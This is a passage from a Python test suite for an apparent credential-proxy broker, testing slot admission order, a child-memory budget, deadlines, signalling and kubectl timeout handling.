        with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
            executor = self.executor(memory_limit_bytes=512 * mib, max_output_bytes=8 * mib)
        self.assertEqual(512 * mib, executor.memory_limit_bytes)
        self.assertIsNone(executor.children_budget_bytes)
        self.assertIsNone(executor.requests_the_budget_admits())
        warning = [line for line in logs.output if "under the floor" in line]
        self.assertEqual(1, len(warning), logs.output)
        self.assertIn("512 MiB", warning[0])
        self.assertIn("544 MiB", warning[0])
        # Slot-only admission, as today: a reservation neither waits nor counts.
        self.hold_a_slot(executor, seconds=1)
        with executor.reserve_child_memory():
            self.assertEqual(0, executor.reserved_bytes)

    def test_a_limit_at_the_floor_enables_the_budget_for_two(self):
        mib = credential_proxy.MEBIBYTE
        floor = credential_proxy.child_memory_budget_floor_bytes(8 * mib)
        self.assertEqual(544 * mib, floor)
        self.assertEqual(credential_proxy.CHILD_MEMORY_BUDGET_FLOOR_BYTES_AT_DEFAULT_CAP, floor)
        executor = self.executor(memory_limit_bytes=floor, max_output_bytes=8 * mib)
        self.assertEqual(2, executor.requests_the_budget_admits())
        self.assertIsNotNone(executor.children_budget_bytes)

    def test_slots_are_granted_in_arrival_order(self):
        # Under sustained saturation the request that has waited longest must
        # be the next served, and the one refused after the wait must be the
        # one that waited it: a semaphore's lapsing timed acquire rejoins at
        # the back and does neither. The holder keeps its slot until told to
        # let go, so the four are queued before any can be admitted, however
        # slowly the runner starts threads.
        executor = self.executor(max_concurrent_commands=1)
        release = threading.Event()
        held = threading.Event()

        def hold():
            with executor.request_slot():
                held.set()
                release.wait(10)

        holder = threading.Thread(target=hold)
        holder.start()
        self.addCleanup(holder.join)
        self.assertTrue(held.wait(5), "the slot holder never got its slot")
        admitted = []
        lock = threading.Lock()

        def wait_in_line(label):
            with executor.request_slot():
                with lock:
                    admitted.append(label)

        threads = []
        for index, label in enumerate(("first", "second", "third", "fourth")):
            thread = threading.Thread(target=wait_in_line, args=(label,))
            thread.start()
            threads.append(thread)
            # Each joins the queue before the next is started, so arrival
            # order is known rather than raced.
            deadline = time.monotonic() + 5
            while executor.queued_requests < index + 1:
                if time.monotonic() > deadline:
                    self.fail(f"{label} never joined the queue")
                time.sleep(0.01)
        release.set()
        for thread in threads:
            thread.join()

        self.assertEqual(["first", "second", "third", "fourth"], admitted)

    def hold_a_slot(self, executor, seconds):
        """Hold a request slot for `seconds` on another thread; return once held.

        The holder sets an event once it has the slot, so the caller waits on
        the fact rather than on a sleep that a loaded runner can outrun.
        """
        held = threading.Event()

        def hold():
            with executor.request_slot():
                held.set()
                time.sleep(seconds)

        thread = threading.Thread(target=hold)
        thread.start()
        self.addCleanup(thread.join)
        self.assertTrue(held.wait(5), "the slot holder never got its slot")
        return thread

    def test_a_request_past_the_cap_waits_for_a_slot(self):
        executor = self.executor(max_concurrent_commands=1)
        self.hold_a_slot(executor, seconds=1)

        started = time.monotonic()
        with executor.request_slot():
            waited = time.monotonic() - started

        # It was admitted after the holder finished, not beside it.
        self.assertGreaterEqual(waited, 0.5)

    def test_a_request_that_waits_too_long_for_a_slot_is_refused(self):
        executor = self.executor(max_concurrent_commands=1)
        holder = self.hold_a_slot(executor, seconds=2)

        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                with executor.request_slot():
                    self.fail("a slot was granted while the holder still had it")

        self.assertIn("limit of 1 concurrent commands", str(raised.exception))
        self.assertIn("without reaching a free slot", str(raised.exception))
        # The refusal released nothing it did not hold: the slot is still the
        # holder's, and comes back when it ends.
        holder.join()
        with executor.request_slot():
            pass

    def test_a_wait_for_a_slot_is_logged(self):
        # The log line is what an operator sizing the cap reads; the command's
        # own duration does not include the wait, since `_execute` starts its
        # clock after admission.
        executor = self.executor(max_concurrent_commands=1)
        self.hold_a_slot(executor, seconds=2)

        queued_at = time.monotonic()
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_LOG_MS", 100):
            with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
                with executor.request_slot():
                    waited_ms = (time.monotonic() - queued_at) * 1000
                    result = executor.execute_internal(["/bin/echo", "after the wait"])

        self.assertTrue(
            any("request waited" in line and "for a slot" in line for line in logs.output)
        )
        # Measured against the wait rather than a fixed bound: a loaded runner
        # can take half a second to fork an echo, but never the two seconds the
        # command would report if its clock had started in the queue.
        self.assertGreater(waited_ms, 1000)
        self.assertLess(result.duration_ms, waited_ms / 2)

    # ---- The child memory budget at admission (design §2.2, §2.3) ----------

    def budgeted(self, admits, max_concurrent_commands=8, max_output_bytes=1024):
        """An executor whose budget admits exactly `admits` slot-taking requests."""
        per_request = (
            credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES
            + credential_proxy.OUTPUT_COPIES_PER_COMMAND * max_output_bytes
        )
        limit = (
            credential_proxy.BROKER_RESIDENT_RESERVE_BYTES
            + admits * per_request
        )
        # A budget for one is under the production floor and would be treated
        # as absent; the floor is lowered for construction only, so the
        # admission tests can hold the one reservation that blocks the next.
        floor = min(admits, credential_proxy.BUDGET_MINIMUM_ADMITTED_REQUESTS)
        with mock.patch.object(credential_proxy, "BUDGET_MINIMUM_ADMITTED_REQUESTS", floor):
            executor = self.executor(
                max_concurrent_commands=max_concurrent_commands,
                max_output_bytes=max_output_bytes,
                memory_limit_bytes=limit,
            )
        self.assertEqual(admits, executor.requests_the_budget_admits())
        return executor

    def test_a_request_that_fits_a_slot_but_not_the_budget_waits(self):
        # Eight slots, a budget for one: the second request waits for the
        # first's reservation, not for a slot.
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=1)
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)

        started = time.monotonic()
        with executor.request_slot():
            waited = time.monotonic() - started
        self.assertGreaterEqual(waited, 0.5)
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_request_still_waiting_at_the_bound_is_refused_naming_the_budget(self):
        executor = self.budgeted(admits=1)
        holder = self.hold_a_slot(executor, seconds=2)

        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                with executor.request_slot():
                    self.fail("admitted past the budget")
        message = str(raised.exception)
        self.assertIn("memory budget", message)
        self.assertIn("128 MiB reserved", message)
        self.assertIn("MiB of output allowance for 1 requests", message)
        self.assertNotIn("concurrent commands", message)
        holder.join()
        with executor.request_slot():
            pass

    def test_the_output_term_is_charged_for_slots_in_use_not_the_cap(self):
        _without_interactive_headroom(self)
        # Budget for exactly two requests at a 1 KiB cap. With the output
        # allowance charged for the cap of eight up front, the first request
        # would cost 128 MiB + 8 x 6 KiB and the second would not fit, since
        # the budget holds only 2 x (128 MiB + 6 KiB).
        executor = self.budgeted(admits=2, max_concurrent_commands=8)
        release = threading.Event()
        held = []

        def hold():
            with executor.request_slot():
                held.append(1)
                release.wait(5)

        threads = [threading.Thread(target=hold) for _ in range(2)]
        for thread in threads:
            thread.start()
            self.addCleanup(thread.join)
        self.addCleanup(release.set)
        deadline = time.monotonic() + 5
        while len(held) < 2 and time.monotonic() < deadline:
            time.sleep(0.01)
        self.assertEqual(2, len(held), "two requests should fit the budget at once")
        self.assertEqual(2 * credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        release.set()

    def test_four_requests_fit_at_the_defaults_and_a_fifth_waits(self):
        _without_interactive_headroom(self)
        # Design §2.2: a 1024 MiB limit and an 8 MiB output cap leave 832 MiB
        # for children, four requests of 128 + 6 x 8 MiB. Without the
        # slots-in-use output term a fifth would fit (5 x 128 = 640 <= 832).
        mib = credential_proxy.MEBIBYTE
        executor = self.executor(
            memory_limit_bytes=1024 * mib, max_output_bytes=8 * mib, max_concurrent_commands=8
        )
        self.assertEqual(4, executor.requests_the_budget_admits())
        release = threading.Event()
        held = []

        def hold():
            with executor.request_slot():
                held.append(1)
                release.wait(5)

        threads = [threading.Thread(target=hold) for _ in range(4)]
        for thread in threads:
            thread.start()
            self.addCleanup(thread.join)
        self.addCleanup(release.set)
        deadline = time.monotonic() + 5
        while len(held) < 4 and time.monotonic() < deadline:
            time.sleep(0.01)
        self.assertEqual(4, executor.slots_in_use)

        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
            with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                with executor.request_slot():
                    self.fail("a fifth request was admitted at the defaults")
        self.assertIn("memory budget", str(raised.exception))
        release.set()

    def test_a_wait_for_the_budget_is_logged(self):
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=2)
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_LOG_MS", 100):
            with self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
                with executor.request_slot():
                    pass
        self.assertTrue(
            any("for memory budget" in line and "128 MiB reserved for children" in line for line in logs.output),
            logs.output,
        )

    def test_a_wait_behind_a_budget_held_head_is_logged_as_the_budget(self):
        _without_interactive_headroom(self)
        # Two slots of eight in use fill the budget: the head waits for it and
        # the slot taker behind it never sees the slot cap full. Both are
        # admitted on the one wake that frees the budget, and neither wait was
        # for a slot.
        executor = self.budgeted(admits=2)
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        self.hold_a_slot_until(executor, release)
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_LOG_MS", 100), \
             self.assertLogs(credential_proxy.LOGGER, level="INFO") as logs:
            head = self.queue_a_slot_taker(executor)
            behind = self.queue_a_slot_taker(executor)
            time.sleep(3 * credential_proxy.COMMAND_SLOT_POLL_SECONDS)
            release.set()
            head.join(5)
            behind.join(5)
        waits = [line for line in logs.output if "request waited" in line]
        self.assertEqual(2, len(waits), logs.output)
        self.assertTrue(all("for memory budget" in line for line in waits), waits)
        self.assertFalse(any("slots were busy" in line for line in waits), waits)

    def test_a_request_queued_behind_a_budget_held_head_is_refused_naming_the_budget(self):
        # Eight slots, one in use: the head waits for the budget, and the
        # request behind it never reaches the head. The slot cap held neither.
        executor = self.budgeted(admits=1)
        holder = self.hold_a_slot(executor, seconds=2)
        head_refused = []

        def head():
            try:
                with executor.request_slot():
                    pass
            except credential_proxy.CommandSlotUnavailable as error:
                head_refused.append(str(error))

        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.6):
            head_thread = threading.Thread(target=head)
            head_thread.start()
            deadline = time.monotonic() + 5
            while executor.queued_requests < 1:
                if time.monotonic() > deadline:
                    self.fail("the head never joined the queue")
                time.sleep(0.01)
            with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
                with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                    with executor.request_slot():
                        self.fail("admitted past the budget")
            head_thread.join()
        message = str(raised.exception)
        self.assertIn("memory budget", message)
        self.assertNotIn("concurrent commands", message)
        self.assertEqual(1, executor.slots_in_use)
        holder.join()

    def queue_a_slot_taker(self, executor, refused=None, interactive=False):
        """Queue a slot-taking request on another thread and return once it
        is in the queue; a refusal at the bound is recorded in `refused`."""

        def head():
            try:
                with executor.request_slot(interactive=interactive):
                    pass
            except credential_proxy.CommandSlotUnavailable as error:
                if refused is not None:
                    refused.append(str(error))

        queued_before = executor.queued_requests
        thread = threading.Thread(target=head)
        thread.start()
        self.addCleanup(thread.join)
        deadline = time.monotonic() + 5
        while executor.queued_requests <= queued_before:
            if time.monotonic() > deadline:
                self.fail("the slot taker never joined the queue")
            time.sleep(0.01)
        return thread

    def hold_a_slot_until(self, executor, release):
        """Hold a request slot on another thread until `release` is set."""
        held = threading.Event()

        def hold():
            with executor.request_slot():
                held.set()
                release.wait(5)

        thread = threading.Thread(target=hold)
        thread.start()
        self.addCleanup(thread.join)
        self.addCleanup(release.set)
        self.assertTrue(held.wait(5), "the slot holder never got its slot")
        return thread

    def test_a_reservation_is_admitted_past_a_head_the_slot_cap_holds(self):
        # One slot, a budget for eight: the head waits for the slot cap only,
        # so the slot-less reservation behind it, which fits, goes first.
        executor = self.budgeted(admits=8, max_concurrent_commands=1)
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        self.queue_a_slot_taker(executor)

        started = time.monotonic()
        with executor.reserve_child_memory():
            self.assertLess(time.monotonic() - started, 0.5)
            self.assertEqual(1, executor.queued_requests, "the head should still be queued")
            self.assertEqual(1, executor.slots_in_use)
            self.assertEqual(2 * credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        release.set()

    def test_a_reservation_queued_behind_a_slot_held_head_is_admitted_past_it(self):
        # Same shape, with the head refused at its own bound: the reservation
        # never waits for it and is never refused.
        executor = self.budgeted(admits=8, max_concurrent_commands=1)
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        refused = []
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.6):
            head_thread = self.queue_a_slot_taker(executor, refused)
            with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.2):
                with executor.reserve_child_memory():
                    self.assertEqual(1, executor.queued_requests)
            head_thread.join()
        self.assertEqual(1, len(refused))
        self.assertIn("1 concurrent commands", refused[0])
        self.assertEqual(1, executor.slots_in_use)
        release.set()

    def test_a_fitting_reservation_keeps_its_place_behind_a_budget_held_head(self):
        # Eight slots, one in flight. The budget is one slot-taker's worth plus
        # one reservation and a byte: the next slot-taker (which also carries
        # an output allowance) does not fit, the reservation behind it does.
        # Admitting the reservation would take budget the head is waiting for.
        mib = credential_proxy.MEBIBYTE
        executor = self.budgeted(admits=1, max_output_bytes=mib)
        executor.children_budget_bytes += credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES + 1
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        self.assertFalse(executor._fits_budget(takes_slot=True))
        self.assertTrue(executor._fits_budget(takes_slot=False))
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 2):
            self.queue_a_slot_taker(executor)
            with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.3):
                with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                    with executor.reserve_child_memory():
                        self.fail("admitted ahead of a head the budget holds")
            release.set()
        message = str(raised.exception)
        self.assertIn("admission queue is held by requests waiting for its child memory budget", message)
        self.assertIn("waited 0.3s behind them", message)
        self.assertNotIn("without fitting", message)
        self.assertNotIn("concurrent commands", message)

    def test_a_fitting_reservation_keeps_its_place_behind_an_interactive_head_the_budget_holds(self):
        # The pressure clamp is on: a background command holds the one slot
        # the clamp leaves, and the interactive head has the reserved slot
        # free, so what holds it is the budget (one slot-taker's worth plus
        # one reservation and a byte). The reservation behind it fits, and
        # admitting it would take the budget the head is waiting for; the
        # cap it is read against is the head's own, not the background cap.
        mib = credential_proxy.MEBIBYTE
        executor = self.budgeted(admits=1, max_output_bytes=mib)
        executor.children_budget_bytes += credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES + 1
        executor.watermark_gate = types.SimpleNamespace(clamps_concurrency=True)
        self.assertEqual(1, executor._effective_cap())
        self.assertEqual(2, executor._effective_cap(interactive=True))
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        self.assertFalse(executor._fits_budget(takes_slot=True))
        self.assertTrue(executor._fits_budget(takes_slot=False))
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 2):
            self.queue_a_slot_taker(executor, interactive=True)
            with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.3):
                with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                    with executor.reserve_child_memory():
                        self.fail("admitted ahead of an interactive head the budget holds")
            self.assertEqual(1, executor.queued_requests, "the interactive head should still be queued")
            release.set()
        message = str(raised.exception)
        self.assertIn("admission queue is held by requests waiting for its child memory budget", message)
        self.assertIn("waited 0.3s behind them", message)

    def test_a_reservation_that_does_not_fit_is_not_admitted_past_a_slot_held_head(self):
        # One slot, a budget for one: the head waits for the slot cap, but the
        # reservation behind it does not fit the budget either, so it waits
        # and is refused naming the budget.
        executor = self.budgeted(admits=1, max_concurrent_commands=1)
        release = threading.Event()
        self.hold_a_slot_until(executor, release)
        self.assertFalse(executor._fits_budget(takes_slot=False))
        with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 2):
            self.queue_a_slot_taker(executor)
            with mock.patch.object(credential_proxy, "COMMAND_SLOT_WAIT_SECONDS", 0.3):
                with self.assertRaises(credential_proxy.CommandSlotUnavailable) as raised:
                    with executor.reserve_child_memory():
                        self.fail("admitted past the budget")
            release.set()
        message = str(raised.exception)
        self.assertIn("child memory budget", message)
        self.assertIn("without fitting", message)
        self.assertNotIn("admission queue", message)

    @staticmethod
    def wait_for_a_slot(executor):
        """Queue for a slot and let it go at once; a refusal is fine."""
        try:
            with executor.request_slot():
                pass
        except credential_proxy.CommandSlotUnavailable:
            pass

    def test_a_slot_less_reservation_skips_the_queue_when_the_budget_is_off(self):
        # Disabled, admission is by slot alone: a route that takes no slot
        # never waits, however full the slots are.
        executor = self.executor(max_concurrent_commands=1)
        self.assertIsNone(executor.children_budget_bytes)
        self.hold_a_slot(executor, seconds=2)
        waiter = threading.Thread(target=self.wait_for_a_slot, args=(executor,))
        waiter.start()
        self.addCleanup(waiter.join)
        deadline = time.monotonic() + 5
        while executor.queued_requests < 1:
            if time.monotonic() > deadline:
                self.fail("the slot taker never joined the queue")
            time.sleep(0.01)
        started = time.monotonic()
        with executor.reserve_child_memory():
            self.assertTrue(getattr(executor._request_budget, "reserved", False))
            self.assertEqual(1, executor.queued_requests)
            self.assertEqual(0, executor.reserved_bytes)
        self.assertLess(time.monotonic() - started, 0.5)
        self.assertFalse(getattr(executor._request_budget, "reserved", False))

    def test_a_request_too_large_for_an_empty_budget_is_admitted_with_one_warning(self):
        # The degenerate case (§2.3): a budget so small that nothing fits must
        # not refuse every command forever. A limit that small is under the
        # floor and disables the budget at construction, so this branch is
        # defensive, reachable only if the resident reserve or the cost move at
        # runtime; the test lowers the budget after construction to reach it.
        executor = self.budgeted(admits=2)
        executor.children_budget_bytes = executor._request_cost_bytes(takes_slot=True) - 1
        self.assertEqual(0, executor.requests_the_budget_admits())
        with self.assertLogs(credential_proxy.LOGGER, level="WARNING") as logs:
            with executor.request_slot():
                pass
            with executor.request_slot():
                pass
        warnings = [line for line in logs.output if "exceeds the child memory budget" in line]
        self.assertEqual(1, len(warnings), logs.output)

    def test_a_slot_less_reservation_joins_the_same_queue(self):
        # The forge refresh route reserves without a slot (§2.1); it waits in
        # arrival order behind slot takers, except past those that only the
        # full slot cap holds, and is released with the block.
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=1)
        started = time.monotonic()
        with executor.reserve_child_memory():
            self.assertTrue(getattr(executor._request_budget, "reserved", False))
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
            self.assertEqual(0, executor.slots_in_use)
            waited = time.monotonic() - started
        self.assertGreaterEqual(waited, 0.5)
        self.assertEqual(0, executor.reserved_bytes)
        self.assertFalse(getattr(executor._request_budget, "reserved", False))

    def test_a_reservation_is_released_when_the_block_raises(self):
        executor = self.budgeted(admits=1)
        with self.assertRaises(RuntimeError):
            with executor.request_slot():
                raise RuntimeError("the command blew up")
        self.assertEqual(0, executor.reserved_bytes)
        self.assertEqual(0, executor.slots_in_use)

    def test_a_caller_that_hangs_up_while_queued_for_the_budget_is_dropped(self):
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=3)
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.3)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        started = time.monotonic()
        with self.assertRaises(credential_proxy.CallerHungUp):
            with executor.request_slot(caller=ours):
                self.fail("admitted a caller that had hung up")

        # Back before the reservation would have freed, holding nothing.
        self.assertLess(time.monotonic() - started, 2.5)
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
        self.assertEqual(1, executor.slots_in_use)

    def test_an_emptied_group_gets_no_sigkill(self):
        # Once the group is seen empty its id is free for reuse, so the second
        # signal goes only to a group the grace ran out on. The sleep replaces
        # the shell so that the group empties on SIGTERM wherever the test
        # runs: a sleep forked under the shell is reparented at the kill, and
        # under a PID 1 that does not reap it stays a zombie in the group
        # through the whole grace, and the SIGKILL this test says must not be
        # sent is sent.
        sent = []
        real_killpg = os.killpg

        def recording(pgid, signum):
            sent.append(signum)
            return real_killpg(pgid, signum)

        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="exec sleep 10",
        )
        with mock.patch("credential_proxy.os.killpg", recording):
            result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertIn(credential_proxy.signal.SIGTERM, sent)
        self.assertNotIn(credential_proxy.signal.SIGKILL, sent)

    def test_the_kubeconfig_cache_fill_runs_on_the_short_deadline(self):
        # Two silent gcloud calls ahead of the kubectl, inside one request:
        # on the broker-wide deadline they alone could outlast the idle time
        # Envoy allows the stream.
        executor = self.fake_gcloud(self.executor(kubectl_timeout_seconds=7))
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(kwargs.get("timeout_seconds"))
            return original(argv, **kwargs)

        with mock.patch.object(executor, "_execute", record):
            executor._ensure_managed_kubeconfig(target)

        self.assertTrue(seen, "no gcloud ran for the cache fill")
        self.assertEqual({7}, set(seen))

    def test_a_request_s_commands_share_one_deadline(self):
        # Several commands in one request -- a vcs publish's git, a first
        # kubectl's credential fetch -- must not each get the whole broker
        # deadline, or the request's silent worst case is that many deadlines
        # end to end. The first command here spends most of a 2 s budget; the
        # second gets only what is left.
        executor = self.executor(timeout_seconds=2)

        started = time.monotonic()
        with executor.request_slot():
            first = executor.execute_internal(["/bin/sleep", "1.2"])
            second = executor.execute_internal(["/bin/sleep", "5"])
        elapsed = time.monotonic() - started

        self.assertFalse(first.timed_out)
        self.assertTrue(second.timed_out)
        self.assertEqual(124, second.exit_code)
        self.assertLess(elapsed, 5)
        # Outside a request, a command gets the deadline it asked for.
        self.assertFalse(executor.execute_internal(["/bin/sleep", "0.1"]).timed_out)

    def test_commands_take_no_slot_of_their_own(self):
        # A slot is a request's, held by the route around the command and the
        # response; a command never queues on its own. So the kubeconfig
        # cache-fill under `_kubeconfig_lock` and a trusted helper both run
        # inside whatever slot their request holds, and neither can hold a
        # lock while waiting for one.
        executor = self.executor(max_concurrent_commands=1)
        self.hold_a_slot(executor, seconds=2)

        started = time.monotonic()
        result = executor.execute_internal(["/bin/echo", "now"])

        self.assertEqual("now\n", result.stdout)
        self.assertLess(time.monotonic() - started, 1.0)

    # ---- Where a spawn is charged (design §2.1) ------------------------------

    def test_a_spawn_on_a_thread_with_no_reservation_takes_a_transient_one(self):
        # No shipped route reaches this branch once every route reserves at
        # its start; it exists so a new route that forgets to is throttled
        # rather than uncounted.
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=1)
        started = time.monotonic()
        result = executor.execute_internal(["/bin/echo", "now"])
        self.assertEqual("now\n", result.stdout)
        self.assertGreaterEqual(time.monotonic() - started, 0.5)
        self.assertEqual(0, executor.reserved_bytes)

    def test_commands_under_a_request_take_no_second_reservation(self):
        # A kubectl's cold-path gcloud, a vcs verb's several gits: one
        # reservation per request, held by the route, covers them all.
        executor = self.budgeted(admits=1)
        with executor.request_slot():
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)
            with mock.patch.object(
                executor,
                "reserve_child_memory",
                side_effect=AssertionError("a second reservation was taken"),
            ):
                result = executor.execute_internal(["/bin/echo", "inside"])
            self.assertEqual("inside\n", result.stdout)
            self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)

    def test_a_transient_reservation_is_released_after_a_timed_out_command(self):
        # Review focus 2.
        executor = self.budgeted(admits=1)
        result = executor._execute(["/bin/sleep", "5"], timeout_seconds=0.2)
        self.assertTrue(result.timed_out)
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_transient_reservation_is_released_when_popen_raises(self):
        executor = self.budgeted(admits=1)
        with self.assertRaises(FileNotFoundError):
            executor._execute(["/nonexistent/binary"])
        self.assertEqual(0, executor.reserved_bytes)

    def test_a_caller_that_hangs_up_while_queued_for_a_transient_reservation_spawns_nothing(self):
        executor = self.budgeted(admits=1)
        self.hold_a_slot(executor, seconds=2)
        ours, theirs = socket.socketpair()
        self.addCleanup(ours.close)

        def hang_up():
            time.sleep(0.3)
            theirs.close()

        threading.Thread(target=hang_up, daemon=True).start()
        with mock.patch.object(credential_proxy.subprocess, "Popen", wraps=subprocess.Popen) as popen:
            with self.assertRaises(credential_proxy.CallerHungUp):
                executor._execute(["/bin/echo", "never"], caller=ours)
        popen.assert_not_called()
        # Still exactly the holder's reservation: the dropped caller took none.
        self.assertEqual(credential_proxy.REQUEST_CHILD_MEMORY_RESERVE_BYTES, executor.reserved_bytes)

    # ---- Bounding a kubectl that cannot reach its control plane -------------

    def test_kubectl_read_is_given_a_request_timeout_and_the_short_deadline(self):
        # kubectl's own client default is 300s, so an unreachable control plane
        # holds a broker worker for five minutes without these two bounds.
        executor = self.fake_kubectl(self.executor())

        argv, deadline = self.dispatched(executor, ["kubectl", "get", "pods"])

        self.assertIn(
            f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}", argv
        )
        self.assertEqual(executor.kubectl_timeout_seconds, deadline)

    def test_kubectl_keeps_the_request_timeout_its_caller_chose(self):
        # A caller who named a bound has answered the question; overriding it
        # with a shorter one would make the flag a lie.
        executor = self.fake_kubectl(self.executor())

        argv, deadline = self.dispatched(
            executor, ["kubectl", "get", "pods", "--request-timeout=5m"]
        )

        self.assertEqual(
            1, len([arg for arg in argv if arg.startswith("--request-timeout")])
        )
        self.assertIn("--request-timeout=5m", argv)
        self.assertIsNone(deadline)

    def test_kubectl_commands_that_are_meant_to_block_keep_the_broker_deadline(self):
        # `logs`, `wait` and `rollout status` are permitted by command_policy
        # and instructed by a shipped skill, so bounding them at 30s/60s does
        # not turn a hang into a fast failure, it turns a working command into
        # a broken one. The rest are refused a layer earlier today and are here
        # so the deadline stays right if that ever changes.
        executor = self.fake_kubectl(self.executor())
        blocking = (
            ["kubectl", "logs", "-f", "pod/api"],
            ["kubectl", "logs", "--follow", "pod/api"],
            ["kubectl", "get", "pods", "-w"],
            ["kubectl", "get", "pods", "--watch"],
            ["kubectl", "rollout", "status", "deployment/api"],
            ["kubectl", "wait", "--for=condition=Ready", "pod/api"],
            ["kubectl", "delete", "namespace", "scratch"],
            ["kubectl", "exec", "pod/api", "--", "true"],
            ["kubectl", "port-forward", "pod/api", "8080:80"],
            ["kubectl", "--namespace=demo", "wait", "--for=delete", "pod/api"],
            ["kubectl", "-n", "kube-system", "logs", "-f", "pod/api"],
            ["kubectl", "logs", "--follow=true", "pod/api"],
            ["kubectl", "get", "pods", "--watch=true"],
            ["kubectl", "get", "pods", "--watch-only=true"],
            ["kubectl", "-n", "demo", "rollout", "status", "deployment/api"],
            ["kubectl", "--namespace", "demo", "wait", "--for=condition=Ready", "pod/x"],
            ["kubectl", "--context", "foo", "wait", "--for=delete", "pod/api"],
        )

        for command in blocking:
            with self.subTest(command=" ".join(command)):
                argv, deadline = self.dispatched(executor, command)
                self.assertNotIn(
                    f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}",
                    argv,
                )
                self.assertIsNone(deadline)

    def test_kubectl_detached_global_flag_does_not_exempt_ordinary_reads(self):
        executor = self.fake_kubectl(self.executor())
        argv, deadline = self.dispatched(
            executor, ["kubectl", "-n", "kube-system", "get", "pods"]
        )
        self.assertIn(
            f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}",
            argv,
        )
        self.assertEqual(executor.kubectl_timeout_seconds, deadline)

    def test_kubectl_filename_flag_is_not_mistaken_for_logs_follow(self):
        # `-f` is `--filename` on every verb except `logs`. Reading it as "this
        # streams" would exempt most of the write path from the bound.
        executor = self.fake_kubectl(self.executor())

        argv, deadline = self.dispatched(
            executor, ["kubectl", "apply", "-f", "manifest.yaml"]
        )

        self.assertIn(
            f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}", argv
        )
        self.assertEqual(executor.kubectl_timeout_seconds, deadline)

    # ---- A describe keeps its Events on kubectl 1.36 ------------------------

    def test_a_describe_with_no_form_of_show_events_is_run_with_it(self):
        # kubectl 1.36 prints no Events when a describe matches more than one
        # object, and whether it will is the server's answer, not the argv's:
        # so every describe gets the flag, a single name included, where it
        # changes nothing.
        executor = self.fake_kubectl(self.executor())
        timeout = f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}"
        describes = (
            ["describe", "pods", "-n", "demo"],
            ["describe", "pod", "api-7d9", "-n", "demo"],
            ["describe", "pods", "api", "worker", "-n", "demo"],
            ["describe", "nodes"],
            ["describe", "pods", "-A", "-l", "app=api"],
            ["describe", "-f", "manifest.yaml"],
            ["-n", "demo", "describe", "deploy/api"],
            ["--namespace=demo", "describe", "pods"],
            ["--context", "prod", "describe", "pods"],
            # After `--` a word is a name, so this is not the caller's flag.
            ["describe", "pods", "-n", "demo", "--", "--show-events=false"],
            ["describe", "pods", "--", "--show-events"],
